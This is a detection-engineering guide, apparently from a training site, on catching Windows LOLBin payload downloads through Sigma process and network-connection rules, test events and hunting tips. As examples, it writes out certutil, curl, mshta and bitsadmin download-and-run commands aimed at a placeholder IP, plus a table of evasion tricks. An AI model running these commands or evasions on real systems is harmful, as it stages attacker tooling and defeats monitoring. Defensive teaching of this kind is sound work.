---
icon: hunt
title: LOLBin downloads
description: Catch curl, mshta, certutil and BITS fetching payloads, by the connection they make as well as the command line an operator controls.
badges: ["Sysmon 3", "16403", "T1105", "filters"]
attack: ["T1105", "T1197", "T1218.005"]
---

> [!TIP] Do this
> 1. Alert when `certutil.exe`, `mshta.exe`, `curl.exe`, `regsvr32.exe` or `rundll32.exe` opens a connection to an address outside your own ranges (Sysmon event 3).
> 2. For BITS, alert on BITS-Client event 3 from programs outside an allowlist, as [BITS jobs](/docs/deeper/bits-jobs) sets out, instead of on `bitsadmin.exe`, because the download runs inside the BITS service whichever client asked for it.
> 3. Keep the command-line rules as a cheap first layer, and exclude your own scripts by parent path in a [filter file](/docs/pipelines/filters).

## Downloads without a browser

Once an operator has a shell, the next step is usually to fetch a second-stage tool, and doing it with a binary Windows already ships keeps them off the "new executable" alerts. Each of these tools shows you a different amount. `certutil` and `curl` make the connection themselves, `mshta` fetches and runs an HTA in one go, and `bitsadmin` or PowerShell's `Start-BitsTransfer` only queue a job that the BITS service runs later from `svchost.exe`.

| Typical command | Process that connects | Best evidence |
| --- | --- | --- |
| `certutil -urlcache -f http://203.0.113.9/a.exe a.exe` | `certutil.exe` | Sysmon 3, plus the [windash](/docs/deeper/windash) command-line rule |
| `curl -o a.dll http://203.0.113.9/a.dll` | `curl.exe` | Sysmon 3 |
| `mshta http://203.0.113.9/x.hta` | `mshta.exe` | Sysmon 3 |
| `bitsadmin /transfer j http://203.0.113.9/a.exe C:\Users\Public\a.exe` | `svchost.exe` (BITS) | BITS-Client event 16403 with `RemoteName` |
| `Start-BitsTransfer -Source http://203.0.113.9/a.exe` | `svchost.exe` (BITS) | BITS-Client event 16403 |

The operator writes the command line, so every rule you write on it is a rule they can study and step around. The operating system makes the connection on their behalf, and the process name on it is much harder to change.

## Common rule failures

This rule follows SigmaHQ's command-line rules for [bitsadmin](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_bitsadmin_download.yml) and [mshta](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_mshta_http.yml), folded into one and extended to `curl`.

```sigma live exercise targets="splunk,esql@ecs_windows,kusto@microsoft_xdr" focus="11-14"
title: LOLBin downloads from a URL
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    Image|endswith:
      - '\curl.exe'
      - '\mshta.exe'
      - '\bitsadmin.exe'
  selection_url:
    CommandLine|contains:
      - 'http://'
      - 'https://'
  condition: all of selection_*
level: medium
```
```json events
[
  {"_expect": true, "_note": "An operator downloads a DLL with curl", "Image": "C:\\Windows\\System32\\curl.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "curl.exe -o C:\\Users\\Public\\a.dll http://203.0.113.9/a.dll"},
  {"_expect": true, "_note": "An operator runs a remote HTA", "Image": "C:\\Windows\\System32\\mshta.exe", "ParentImage": "C:\\Windows\\explorer.exe", "CommandLine": "mshta.exe http://203.0.113.9/x.hta"},
  {"_expect": true, "_note": "curl reads its URL from a config file, so none appears on the command line", "Image": "C:\\Windows\\System32\\curl.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "curl.exe -K C:\\Users\\Public\\c.txt"},
  {"_expect": true, "_note": "mshta runs inline JavaScript that builds the URL from two strings", "Image": "C:\\Windows\\System32\\mshta.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "mshta.exe javascript:a=GetObject(\"script:ht\"+\"tp://203.0.113.9/x.sct\").Exec();close();"},
  {"_expect": false, "_note": "A user checks the curl version", "Image": "C:\\Windows\\System32\\curl.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "curl.exe --version"}
]
```

The config file and the split string both get through, and an operator can produce endless variations of either. Before reading on, try to think of one field, outside the command line, that both of the missed downloads must produce.

## How to fix it

Both missed downloads still connect to `203.0.113.9`, and Sysmon event 3 records that connection with the `Image` that made it. Your fixed rule watches the connections instead of the arguments, which is the idea behind SigmaHQ's [Uncommon Network Connection Initiated By Certutil.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/network_connection/net_connection_win_certutil_initiated_connection.yml), widened to the other download-capable LOLBins and limited to addresses outside the private ranges.

If your monitoring agent runs `curl.exe` against a public status page every five minutes, the filter excludes `curl.exe` connections only when its parent is the agent, by full path. The last event is an operator who runs `curl.exe` from a shell, and it still fires.

```sigma live targets="splunk,esql@ecs_windows" focus="7-23"
title: LOLBin connects to an external address
id: 5a9d1e37-2c4b-4f8a-96e0-7b3c8d1f2e46
logsource:
  product: windows
  category: network_connection
detection:
  selection:
    Image|endswith:
      - '\certutil.exe'
      - '\curl.exe'
      - '\mshta.exe'
      - '\regsvr32.exe'
      - '\rundll32.exe'
    Initiated: 'true'
  filter_main_internal:
    DestinationIp|cidr:
      - '10.0.0.0/8'
      - '172.16.0.0/12'
      - '192.168.0.0/16'
      - '127.0.0.0/8'
  condition: selection and not filter_main_internal
level: high
```
```json events
[
  {"_expect": true, "_note": "curl downloads a DLL from an external server", "Image": "C:\\Windows\\System32\\curl.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "Initiated": "true", "DestinationIp": "203.0.113.9", "DestinationPort": 80},
  {"_expect": true, "_note": "curl reads its URL from a config file and still connects out", "Image": "C:\\Windows\\System32\\curl.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "Initiated": "true", "DestinationIp": "203.0.113.9", "DestinationPort": 443},
  {"_expect": true, "_note": "mshta fetches a scriptlet built from split strings", "Image": "C:\\Windows\\System32\\mshta.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "Initiated": "true", "DestinationIp": "203.0.113.9", "DestinationPort": 80},
  {"_expect": true, "_note": "certutil downloads with en dash switches that a plain command-line rule misses", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "Initiated": "true", "DestinationIp": "198.51.100.23", "DestinationPort": 443},
  {"_expect": false, "_note": "certutil fetches a revocation list from the internal certificate authority", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\svchost.exe", "Initiated": "true", "DestinationIp": "10.20.1.15", "DestinationPort": 80},
  {"_expect": false, "_note": "The Contoso monitoring agent checks a public status page", "Image": "C:\\Windows\\System32\\curl.exe", "ParentImage": "C:\\Program Files\\Contoso\\Monitor\\agent.exe", "Initiated": "true", "DestinationIp": "192.0.2.80", "DestinationPort": 443},
  {"_expect": true, "_note": "An operator runs curl from a shell to the same status page host", "Image": "C:\\Windows\\System32\\curl.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "Initiated": "true", "DestinationIp": "192.0.2.80", "DestinationPort": 443}
]
```
```yaml filter focus="8-10"
title: Contoso monitoring agent uses curl
logsource:
  product: windows
  category: network_connection
filter:
  rules:
    - 5a9d1e37-2c4b-4f8a-96e0-7b3c8d1f2e46 # LOLBin connects to an external address
  selection:
    Image|endswith: '\curl.exe'
    ParentImage: 'C:\Program Files\Contoso\Monitor\agent.exe'
  condition: not selection
```

Sysmon's network events do not carry `ParentImage` themselves, so the filter only works where your pipeline enriches connections with the parent from event 1, as Defender for Endpoint does with `InitiatingProcessParentFileName` in `DeviceNetworkEvents`. Without that, exclude by the destination address instead and accept that an operator who finds the status page can reuse it.

## Red team variations

| Variation | Effect | What still catches it |
| --- | --- | --- |
| Pass the URL through a curl config file, an environment variable or split strings | Command-line rules miss it | The connection rule |
| Copy `certutil.exe` to `C:\Users\Public\cu.exe` | An `endswith` match on `Image` misses it in both rules | Add `OriginalFileName` to the process rule, and see [renamed binaries](/docs/deeper/renamed) |
| Use BITS through PowerShell instead of `bitsadmin` | The download comes from `svchost.exe` | BITS-Client event 16403, as in [BITS Transfer Job Download From Direct IP](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/bits_client/win_bits_client_new_transfer_via_ip_address.yml) |
| Fetch from an internal file share the operator already controls | The private-range filter hides it | Lateral movement rules, and SMB from workstations to workstations |
| Use a domain fronted through a CDN | The connection looks like any HTTPS to a CDN | Only the process name, so the rule still fires, but analysts must not dismiss CDN addresses |

The renamed copy is the row to fix first, because it is the cheapest move for the operator and it breaks both rules at once. Sysmon event 3 carries only the `Image` path, and `OriginalFileName` is only on event 1, so a join on `ProcessGuid` between the two is the version that survives a rename, if your SIEM can run it cheaply.

## Severity

You should run the connection rule at high, since on a workstation `mshta.exe` or `rundll32.exe` reaching an external address is usually hostile, and `certutil.exe` outside revocation checks is close behind. `curl.exe` is noisier because developers use it, so on developer machines you'll want to split it into its own rule at medium and leave the others at high.

## Hunting tips

Your web proxy sees these downloads too, and the user agent gives the tool away. BITS jobs send `Microsoft BITS/` and a version, and `certutil` sends `CertUtil URL Agent`, which SigmaHQ matches in [Bitsadmin to Uncommon IP Server Address](https://github.com/SigmaHQ/sigma/blob/master/rules/web/proxy_generic/proxy_ua_bitsadmin_susp_ip.yml) and [Suspicious User Agent](https://github.com/SigmaHQ/sigma/blob/master/rules/web/proxy_generic/proxy_ua_susp.yml). The string comes from the binary's code, so a renamed `certutil.exe` should still send it, which makes the proxy rule a cheap backstop for the rename row above. The BITS rule only fires when the host ends in a digit, a crude but quiet way to find raw IP addresses.

`certutil -urlcache` keeps its own cache of what it fetched. Each download gets a file under `AppData\LocalLow\Microsoft\CryptnetUrlCache\Content` and an entry under `MetaData` with the source URL, in each user's profile and in the system profile. When the command-line rule fires, you should collect both folders, as deleting the output file leaves the cache in place. Velociraptor's [`Windows.Forensics.CertUtil`](https://github.com/Velocidex/velociraptor/blob/master/artifacts/definitions/Windows/Forensics/CertUtil.yaml) artifact parses the metadata and ships an allowlist of OCSP and certificate hosts. MITRE's CAR-2021-05-007 adds that `-verifyctl` can write its download to the same `Content` folder under a hash name, so your `certutil` command-line rule should list `verifyctl` next to `urlcache`.

## Sigma rules on GitHub

| Rule | Repository | Covers |
| --- | --- | --- |
| [Suspicious File Downloaded From Direct IP Via Certutil.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_certutil_download_direct_ip.yml) | SigmaHQ/sigma | `certutil` download switches with a raw IP address in the URL |
| [Suspicious File Download From IP Via Curl.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_curl_download_direct_ip_susp_extensions.yml) | SigmaHQ/sigma | `curl` fetching scripts or binaries by extension from a raw IP address |
| [Suspicious File Downloaded From File-Sharing Website Via Certutil.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_certutil_download_file_sharing_domains.yml) | SigmaHQ/sigma | `certutil` pulling from paste and file-sharing domains |
| [Bitsadmin to Uncommon IP Server Address](https://github.com/SigmaHQ/sigma/blob/master/rules/web/proxy_generic/proxy_ua_bitsadmin_susp_ip.yml) | SigmaHQ/sigma | Proxy logs, the BITS user agent going to a raw IP address |
| [Suspicious User Agent](https://github.com/SigmaHQ/sigma/blob/master/rules/web/proxy_generic/proxy_ua_susp.yml) | SigmaHQ/sigma | Proxy logs, a list of tool user agents that includes `CertUtil URL Agent` |
| [Remote File Download Via Desktopimgdownldr Utility](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_desktopimgdownldr_remote_file_download.yml) | SigmaHQ/sigma | A lesser-known LOLBin that downloads through the lock screen image setting |
| [CertUtil Downloading Malicious Binaries](https://github.com/mbabinski/Sigma-Rules/blob/main/2024_RedCanary_ThreatDetectionReport/technique_ingress_tools_transfer_certutil_download.yml) | mbabinski/Sigma-Rules | Red Canary's `urlcache` plus `split` pattern, experimental and set to low |

## References

- [SigmaHQ: Uncommon Network Connection Initiated By Certutil.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/network_connection/net_connection_win_certutil_initiated_connection.yml)
- [SigmaHQ: File Download Via Bitsadmin](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_bitsadmin_download.yml)
- [SigmaHQ: Remotely Hosted HTA File Executed Via Mshta.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_mshta_http.yml)
- [SigmaHQ: BITS Transfer Job Download From Direct IP](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/bits_client/win_bits_client_new_transfer_via_ip_address.yml)
- [LOLBAS: Living Off The Land Binaries and Scripts](https://lolbas-project.github.io/)
- [ATT&CK T1105: Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/)
- [Red Canary: Ingress Tool Transfer](https://redcanary.com/threat-detection-report/techniques/ingress-tool-transfer/)
- [MITRE CAR: CertUtil Download With VerifyCtl and Split Arguments](https://github.com/mitre-attack/car/blob/master/analytics/CAR-2021-05-007.yaml)
- [Velociraptor: Windows.Forensics.CertUtil artifact](https://github.com/Velocidex/velociraptor/blob/master/artifacts/definitions/Windows/Forensics/CertUtil.yaml)
- [The DFIR Report: Cobalt Strike and a Pair of SOCKS Lead to LockBit Ransomware](https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/)
- [GuidePoint Security: Interesting Interlock Intrusion, How Interlock Achieves Encryption](https://www.guidepointsecurity.com/blog/interesting-interlock-intrusion-how-interlock-achieves-encryption/)
- [Splunk: Ingress Tool Transfer analytic story](https://research.splunk.com/stories/ingress_tool_transfer/)
- [Elastic: Ingress Transfer via Windows BITS](https://www.elastic.co/docs/reference/security/prebuilt-rules/rules/windows/command_and_control_ingress_transfer_bits)
- [MITRE ATT&CK: DET0060 Detect Ingress Tool Transfers via Behavioral Chain](https://attack.mitre.org/detectionstrategies/DET0060)
